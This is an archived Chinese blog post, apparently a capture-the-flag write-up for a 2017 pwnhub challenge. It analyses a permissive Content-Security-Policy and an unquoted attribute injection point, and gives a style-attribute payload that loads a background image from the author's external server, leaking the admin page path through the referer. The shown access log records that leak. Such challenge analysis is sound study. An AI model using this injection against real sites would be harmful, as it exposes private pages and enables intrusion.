---
title: pwnhub 打开电脑
author: LoRexxar
blog_name: LoRexxar's Blog
blog_url: https://lorexxar.cn/
source_url: https://lorexxar.cn/2017/02/20/pwnhub-open
published_at: '2017-02-19'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- LoRexxar
- hexo-blog
- xss
- csp
- pwnhub
summary: 这是个比较特别的题目，开始上来逛了逛发现其实挺迷的…
license: 版权归原作者所有
content_hash: sha256:fa1cc270ccb29d6aa6e3525c4010b11c8d9743c2350198bb5a40db05e7a3004d
---

> **原文标题**：pwnhub 打开电脑
> **作者 / 博客**：LoRexxar（[LoRexxar's Blog](https://lorexxar.cn/)）
> **原文链接**：<https://lorexxar.cn/2017/02/20/pwnhub-open>
> **发布日期**：2017-02-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这是个比较特别的题目，开始上来逛了逛发现其实挺迷的…

```angelscript
题目介绍

http://52.80.1.108:6666

2017.02.18 20:00:00没有SQL注入，仔细看CSP头。
2017.02.18 12:00:00管理员只爱看有意思的东西，谁关心bug啊哈哈哈哈。
```

看看站内的功能，min.php和max.php可以提交md5，会显示最大或者最小的md5，但是输入的地方存在正则，研究了一下发现不能输入任何符号，也就意味着这里不存在问题。

有个contact和report bug，content提交有趣的md5，但不同的是，没有正则提示，很多都提示提交成功，report bug就更是了，没任何check。

根据提示我们把report bug扔下，研究contact，先看看CSP

CSP

```csp
Content-Security-Policy: default-src *; img-src * data: blob:; frame-src 'self'; script-src 'self' cdn.bootcss.com 'unsafe-eval'; style-src 'self' cdn.bootcss.com 'unsafe-inline'; connect-src * wss:;
```

由于contact和minmax的功能相似，猜测后台的输出方式相似，所以仔细观察min.php，最奇怪的其实是输出点，输出点后没有引号包裹，也就意味着即便使用了htmlspecialchars过滤了”和<，但是我们仍然可以dom ~~xss~~

```routeros
<a id="modal" class="detail" href="#detail" data-toggle="modal"
                          contributor=aaangelwhu hexdata=672e65613167722e333170366572657265726572657265>fffffffffffe53cdbc640fffb934cfb8</a>
```

但是一切的问题都在CSP，内联的脚本是不会被执行的，但这里有好多*啊

```scss
img-src *
style-src unsafe-inline
connect-src *
font-src *
media-src *
object-src *
```

style可以设置啊，然后style里有个~~font-src可以随便设置~~

关于字体的绕过方式，我仍然不知道是不是有效的，但我稍微尝试了下发现语法不同，也许是不熟悉吧，但我肯定是智障了，css可以设置背景图片啊，img-src是*啊，所以payload

```isbl
aaang style=background-image:url('http://119.29.192.14')
```

收到了请求

```accesslog
115.159.200.107 - - [19/Feb/2017:03:21:31 +0800] "GET / HTTP/1.1" 304 0 "http://52.80.1.108:6666/d9aba78484e6d3325f88f0e8826191e9/admin.php" "Mozilla/5.0 (Windows NT 6.3; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/56.0.2924.87 Safari/537.36"
```

但想了一晚上为啥是404，我怕是智障了

![image_1b9a7v94vr64up1alh1jkcq3r9.png-102.8kB](./images/01.webp)

试到flag.php

![image_1b9a8efhs12qe1ktq124drc6podm.png-62.1kB](./images/02.webp)
